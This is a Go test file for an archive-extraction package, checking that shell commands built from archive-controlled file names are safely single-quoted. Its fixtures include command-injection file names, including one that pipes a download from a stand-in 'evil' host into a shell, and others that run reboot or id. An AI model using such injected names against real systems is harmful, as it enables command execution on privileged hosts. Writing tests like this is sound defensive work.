// SPDX-License-Identifier: GPL-3.0-only

package unarchive

import (
	"strings"
	"testing"
)

// In nested mode archivePath comes from a filename found inside the archive,
// so the archive author chooses it. Unquoted, an entry named
// `a;curl evil|sh;.tar` runs that command on the target, privileged.
func Test_ExtractCmd_QuotesArchiveControlledPaths(t *testing.T) {
	hostile := []string{
		"/opt/app/a;curl evil|sh;.tar",
		"/opt/app/$(reboot).tar",
		"/opt/app/`id`.tar",
		"/opt/app/with space.tar",
		"/opt/app/with'quote.tar",
		"/opt/app/a&&id.tar",
	}

	formats := []archiveFormat{
		formatTarGz, formatTarBz2, formatTarXz,
		formatTarZst, formatTar, formatZip,
	}

	for _, path := range hostile {
		for _, f := range formats {
			cmd := f.extractCmd(path, "/opt/app")

			// Every metacharacter must sit inside single quotes, where the
			// shell cannot act on it.
			for _, meta := range []string{";", "|", "&&", "$(", "`"} {
				if !strings.Contains(path, meta) {
					continue
				}
				if outsideQuotes(cmd, meta) {
					t.Errorf("format %d: %q escapes quoting in %q", f, meta, cmd)
				}
			}
		}
	}
}

func Test_ExtractCmd_QuotesDestination(t *testing.T) {
	cmd := formatTar.extractCmd("/opt/app/x.tar", "/opt/a;id;b")
	if outsideQuotes(cmd, ";") {
		t.Errorf("destination not quoted: %q", cmd)
	}
}

// outsideQuotes reports whether needle appears in s outside single quotes.
// Good enough for these assertions: ShellQuote emits only single-quoted
// runs, and escapes an embedded quote by closing and reopening the run.
func outsideQuotes(s, needle string) bool {
	inQuote := false
	for i := 0; i < len(s); i++ {
		if s[i] == '\'' {
			inQuote = !inQuote
			continue
		}
		if inQuote {
			continue
		}
		if strings.HasPrefix(s[i:], needle) {
			return true
		}
	}
	return false
}
